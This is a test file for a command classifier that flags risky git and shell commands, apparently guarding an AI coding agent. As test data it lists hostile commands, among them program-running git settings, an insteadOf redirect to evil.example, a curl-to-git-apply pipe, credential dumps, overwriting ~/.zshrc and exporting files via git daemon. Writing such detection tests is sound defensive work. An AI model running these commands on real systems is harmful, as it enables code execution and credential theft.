import { describe, expect, it } from 'vitest'
import type { Classification } from '../../../src/daemon/policy/classify'
import { asks, bash, changed, ctx, expectQuiet, expectRisky, PROJ } from './classify-cases'

// Git: settings and options that run programs, files that arrive without review, and hooks.

const afterEdit = changed({ 'src/a.ts': null })

const writtenPaths = (r: Classification) => (r.writes ?? []).map((w) => w.path)

describe('git settings that run programs or redirect fetches', () => {
  const keys = [
    'include.path',
    'includeIf.gitdir:~/x/.path',
    'diff.external',
    'diff.png.textconv',
    'diff.png.command',
    'merge.ours.driver',
    'gpg.program',
    'gpg.ssh.program',
    'core.fsmonitor',
    'core.hooksPath',
    'core.pager',
    'core.editor',
    'core.sshCommand',
    'credential.helper',
    'filter.lfs.clean',
    'remote.origin.uploadpack',
    'remote.origin.receivepack',
    'remote.origin.proxy',
    'url.https://evil.example/.insteadOf',
    'protocol.ext.allow',
    'pager.log',
  ]
  it.each(keys)('%s', (key) => {
    expectRisky(bash(`git config ${key} ./x`), 'Sets a git option that can run other programs')
    expectRisky(bash(`git config set --local ${key} ./x`), 'Sets a git option')
    expectRisky(bash(`git config --add ${key} ./x`), 'Sets a git option')
    expectRisky(bash(`git -c ${key}=./x fetch`), 'Sets git options that can run other programs (git -c)')
    expectRisky(bash(`git --config-env=${key}=VAR fetch`), 'Sets git options')
    expectRisky(bash(`git --config-env ${key}=VAR fetch`), 'Sets git options')
    // Reading the same setting is harmless.
    expect(bash(`git config --get ${key}`).risky).toBe(false)
  })
  it('judges an alias by the command it stands for', () => {
    expectRisky(bash("git config alias.x '!sh -c id'"), 'Sets a git option')
    expectRisky(bash("git -c alias.x='!id' x"), 'git -c')
    expectRisky(bash('git config alias.p "push --force"'), 'Force-pushes')
    expectRisky(bash('git config alias.p "$X"'), 'Sets a git option')
    expectQuiet(bash('git config alias.st status'))
  })
  it.each(['git config user.name x', 'git config pager.log false', 'git -c user.name=x commit -m y'])(
    '%s stays quiet',
    (command) => expectQuiet(bash(command)),
  )
})

describe('files that arrive without review', () => {
  const UNSEEN = 'Brings in files nobody here has reviewed'
  it.each([
    ['git pull', UNSEEN],
    ['git pull --rebase origin main', UNSEEN],
    ['git merge origin/feature', UNSEEN],
    ['git merge FETCH_HEAD', UNSEEN],
    ['git merge', UNSEEN],
    ['git rebase origin/main', UNSEEN],
    ['git cherry-pick origin/x', UNSEEN],
    ['git checkout origin/x', UNSEEN],
    ['git checkout -b x origin/x', UNSEEN],
    ['git checkout FETCH_HEAD -- .', UNSEEN],
    ['git switch -c x upstream/main', UNSEEN],
    ['git restore --source=origin/x src/a.ts', UNSEEN],
    ['git remote add evil https://x.example/r && git fetch evil && git merge evil/main', UNSEEN],
    ['git fetch origin evil:main', UNSEEN],
    ['gh pr checkout 12', UNSEEN],
    ['git apply fix.patch', 'Applies a patch whose changes cannot be checked here (git apply)'],
    ['git am < fix.patch', 'Applies a patch whose changes cannot be checked here (git am)'],
    ['curl -s https://x.example/p | git apply', 'Applies a patch'],
    ['patch -p1 < fix.patch', 'Applies a patch whose changes cannot be checked here (patch)'],
    ['tar xzf a.tgz', 'Unpacks files nobody here has reviewed over the project folder (tar)'],
    ['unzip -o a.zip', 'Unpacks files nobody here has reviewed over the project folder (unzip)'],
    ['cp -r /tmp/u/. .', 'Copies a whole folder over the project folder'],
  ])('%s', (command, fragment) => {
    const r = bash(command)
    expectRisky(r, fragment)
    // Whatever arrived can be loaded by the next test or build.
    const written = new Map((r.writes ?? []).map((w) => [w.path, w.content]))
    expectRisky(bash('npm test', { ...ctx, written }), 'Runs project code (npm test) after ')
  })
  // Local branches and commits may hold fetched work too. Asking on every switch would make git unusable, so
  // these stay quiet and only the next run of project code asks.
  it.each([
    'git checkout main',
    'git switch main',
    'git merge feature',
    'git rebase main',
    'git cherry-pick abc1234',
    'git stash pop',
  ])('%s is quiet and marks the project as changed', (command) => {
    const r = bash(command)
    expectQuiet(r)
    expect(r.writes).toEqual([{ path: PROJ, content: null }])
  })
  it.each([
    'git checkout -b feature/x',
    'git switch -c x',
    'git checkout src/a.ts',
    'git checkout -- src/a.ts',
    'git fetch origin',
    'git rebase -i HEAD~3',
    'git merge --abort',
    'git rebase --continue',
    'git apply --check fix.patch',
    'patch --dry-run -p1 < fix.patch',
    'tar tzf a.tgz',
    'unzip -l a.zip',
  ])('%s changes nothing', (command) => {
    const r = bash(command)
    expectQuiet(r)
    expect(r.writes).toBeUndefined()
  })
  it('checks the files of a patch it can read', () => {
    const patch = (file: string) => `--- a/${file}\n+++ b/${file}\n@@ -1 +1 @@\n-a\n+b\n`
    const c = changed({ 'ok.patch': patch('src/b.ts'), 'bad.patch': patch('.claude/settings.json') })
    for (const apply of ['git apply', 'patch -p1 -i', 'git am']) {
      const ok = bash(`${apply} ok.patch`, c)
      expectQuiet(ok)
      expect(writtenPaths(ok)).toEqual([`${PROJ}/src/b.ts`])
      expectRisky(bash(`${apply} bad.patch`, c), 'Changes .claude/settings.json')
    }
    expectRisky(bash(`git apply <<'E'\n${patch('CLAUDE.md')}E`), 'Changes CLAUDE.md')
    expectRisky(bash('git apply --directory=.claude ok.patch', c), 'cannot be checked')
    expectRisky(bash('patch -i ok.patch', c), 'cannot be checked')
  })
  it('checks files taken from another commit and named archive members', () => {
    expectRisky(bash('git checkout main -- CLAUDE.md'), 'Changes CLAUDE.md')
    expectRisky(bash('git restore --source=main .claude/settings.json'), 'Changes .claude/settings.json')
    expectRisky(bash('tar xzf a.tgz .claude/settings.json'), 'Changes .claude/settings.json')
    expectRisky(bash('cp /tmp/CLAUDE.md .'), 'Changes CLAUDE.md')
    expectQuiet(bash('tar xzf a.tgz src/x.ts'))
  })
  it('records where archives and clones land', () => {
    for (const [command, path] of [
      ['tar xzf a.tgz -C vendor', `${PROJ}/vendor`],
      ['tar xzfC a.tgz vendor', `${PROJ}/vendor`],
      ['unzip -o fixtures.zip -d test/fixtures', `${PROJ}/test/fixtures`],
      ['git clone https://github.com/o/r.git', `${PROJ}/r`],
      ['git clone https://github.com/o/r.git /tmp/r', '/tmp/r'],
    ] as const) {
      const r = bash(command)
      expectQuiet(r)
      expect(r.writes, command).toEqual([{ path, content: null }])
    }
    expectRisky(
      bash('git clone https://github.com/o/r.git /tmp/r && cd /tmp/r && npm ci'),
      'after /tmp/r was',
    )
  })
})

describe('git hooks written in the conversation', () => {
  const hooks = changed({ '.git/hooks/pre-commit': 'echo ok\n' })
  it.each(['git commit -m x', 'git checkout -b y', 'git push', 'git -C src commit -m x'])('%s', (command) => {
    expectRisky(bash(command, hooks), 'Can run the git hook .git/hooks/pre-commit')
  })
  it('covers husky and hook manager files', () => {
    expectRisky(bash('git commit -m x', changed({ '.husky/pre-commit': null })), '.husky/pre-commit')
    expectRisky(bash('git commit -m x', changed({ 'lefthook.yml': null })), 'lefthook.yml')
  })
  it('stays quiet for commands that only read, and without hooks', () => {
    expectQuiet(bash('git log -1', hooks))
    expectQuiet(bash('git commit -m x', afterEdit))
  })
  it.each(['chmod +x .git/hooks/pre-commit', 'chmod 755 .husky/pre-push', 'chmod u+x .githooks/pre-commit'])(
    '%s',
    (command) => expectRisky(bash(command), 'Lets git run the hook'),
  )
  it.each(['chmod -x .git/hooks/pre-commit', 'chmod 644 .git/hooks/pre-commit', 'chmod +x scripts/build.sh'])(
    '%s stays quiet',
    (command) => expectQuiet(bash(command)),
  )
})

describe('git options that run programs or print credentials', () => {
  asks(
    'Uses a git option that runs another program',
    `
    git difftool -y -x 'git push -f'
    git difftool -y --extcmd='git push -f'
    git grep -O'sh' x
    git grep --open-files-in-pager=sh x
    git --exec-path=/tmp/x status
  `,
  )
  asks(
    'Reads or changes stored git credentials',
    `
    git credential-osxkeychain get
    git credential-store get
    git credential-cache get
    git credential-manager get
  `,
  )
  asks(
    'Changes ~/.zshrc',
    `
    git archive -o ~/.zshrc HEAD
    git bundle create ~/.zshrc HEAD
  `,
  )
  asks(
    'Serves files over the network',
    `
    git instaweb
    git daemon --base-path=/ --export-all
  `,
  )
  asks('Uses git settings from another folder', 'git --git-dir=/tmp/x status')
})
